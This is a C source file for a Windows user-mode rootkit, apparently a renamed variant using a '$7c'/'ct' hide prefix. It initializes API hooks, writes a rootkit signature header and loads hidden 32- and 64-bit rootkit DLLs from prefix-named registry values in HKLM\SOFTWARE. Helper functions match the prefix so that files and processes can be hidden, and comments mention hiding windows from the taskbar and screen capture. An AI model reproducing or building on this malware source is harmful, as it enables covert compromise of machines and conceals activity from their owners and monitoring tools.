#include "Rootkit.h"
#include "Hooks.h"
#include "Config.h"
#include "WindowAffinity.h"
#include "ctdef.h"
#include "ctbuild.h"
#include "ctheader.h"
#include <Shlwapi.h>

static BOOL RootkitInitialized;


// Diagnostics: append a stage marker to %TEMP%\\curtain-init.log so the init path can be traced.
static VOID InitLog(LPCWSTR stage)
{
	WCHAR path[MAX_PATH + 1];
	HANDLE file;
	DWORD written;

	if (!GetTempPathW(MAX_PATH, path)) return;
	lstrcatW(path, L"curtain-init.log");
	file = CreateFileW(path, FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	if (file == INVALID_HANDLE_VALUE) return;
	WriteFile(file, stage, (DWORD)(lstrlenW(stage) * sizeof(WCHAR)), &written, NULL);
	WriteFile(file, L"\r\n", 2 * sizeof(WCHAR), &written, NULL);
	CloseHandle(file);
}

BOOL InitializeRootkit(DWORD featureMask)
{
	// If the process starts with $7c, do not load ct.
	InitLog(L"enter");
	WCHAR executablePath[MAX_PATH + 1];
	if (FAILED(GetModuleFileNameW(NULL, executablePath, MAX_PATH))) { InitLog(L"fail:module-name"); return FALSE; }
	if (HasPrefix(PathFindFileNameW(executablePath))) { InitLog(L"skip:prefix"); return FALSE; }

	// Normalize the mask: 0 means "everything" for legacy callers.
	if (!featureMask) featureMask = CT_FEATURE_ALL;
	featureMask &= CT_FEATURE_ALL;

	// Write the ct header, including the build number and the installed feature subset.
	if (!WriteCTHeader(CT_SIGNATURE, DetachRootkit, (WORD)CT_BUILD_NUMBER, (WORD)featureMask)) return FALSE;
	InitLog(L"header-ok");

	if (!RootkitInitialized)
	{
		RootkitInitialized = TRUE;

		// Let the window module know which features were requested.
		SetWindowAffinityFeatures(featureMask);


		// Initialize configuration system.
		InitLog(L"config-start");
		InitializeConfig();
		InitLog(L"config-started");

		// Attach the hooks of the requested feature subset only.
		InitLog(L"hooks-start");
		InitializeHooks(featureMask);
		InitLog(L"hooks-done");

		// Get both ct DLL's.
		HKEY key;
		if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE", 0, KEY_QUERY_VALUE | KEY_WOW64_64KEY, &key) == ERROR_SUCCESS &&
			RegQueryValueExW(key, HIDE_PREFIX L"dll32", NULL, NULL, NULL, &RootkitDll32Size) == ERROR_SUCCESS &&
			RegQueryValueExW(key, HIDE_PREFIX L"dll64", NULL, NULL, NULL, &RootkitDll64Size) == ERROR_SUCCESS)
		{
			LPBYTE dll32 = NEW_ARRAY(BYTE, RootkitDll32Size);
			LPBYTE dll64 = NEW_ARRAY(BYTE, RootkitDll64Size);

			if (RegQueryValueExW(key, HIDE_PREFIX L"dll32", NULL, NULL, dll32, &RootkitDll32Size) == ERROR_SUCCESS &&
				RegQueryValueExW(key, HIDE_PREFIX L"dll64", NULL, NULL, dll64, &RootkitDll64Size) == ERROR_SUCCESS)
			{
				RootkitDll32 = dll32;
				RootkitDll64 = dll64;
			}
			else
			{
				FREE(dll32);
				FREE(dll64);
			}
		}
	}

	InitLog(L"exit-ok");
	return TRUE;
}
VOID UninitializeRootkit()
{
	if (RootkitInitialized)
	{
		RootkitInitialized = FALSE;

		// Remove the ct header.
		RemoveCTHeader();

		// Put the windows back the way they were (taskbar style, capture exclusion) before the hooks
		// go away. Without this, a detach would leave windows hidden from the taskbar / captures until
		// the owning process restarts, which is exactly the "other programs look wrong" symptom.
		RestoreWindowState();

		// Uninitialize configuration system.
		UninitializeConfig();

		// Detach hooks.
		UninitializeHooks();

		FREE(RootkitDll32);
		FREE(RootkitDll64);
	}
}
static VOID DetachRootkit()
{
	// A thread was created with a pointer to DetachRootkit(), thus requesting the rootkit to remove itself gracefully.
	UninitializeRootkit();
}

BOOL HasPrefix(LPCWSTR str)
{
	return str && !StrCmpNIW(str, HIDE_PREFIX, HIDE_PREFIX_LENGTH);
}
BOOL HasPrefixU(UNICODE_STRING str)
{
	return str.Buffer && str.Length / sizeof(WCHAR) >= HIDE_PREFIX_LENGTH && !StrCmpNIW(str.Buffer, HIDE_PREFIX, HIDE_PREFIX_LENGTH);
}






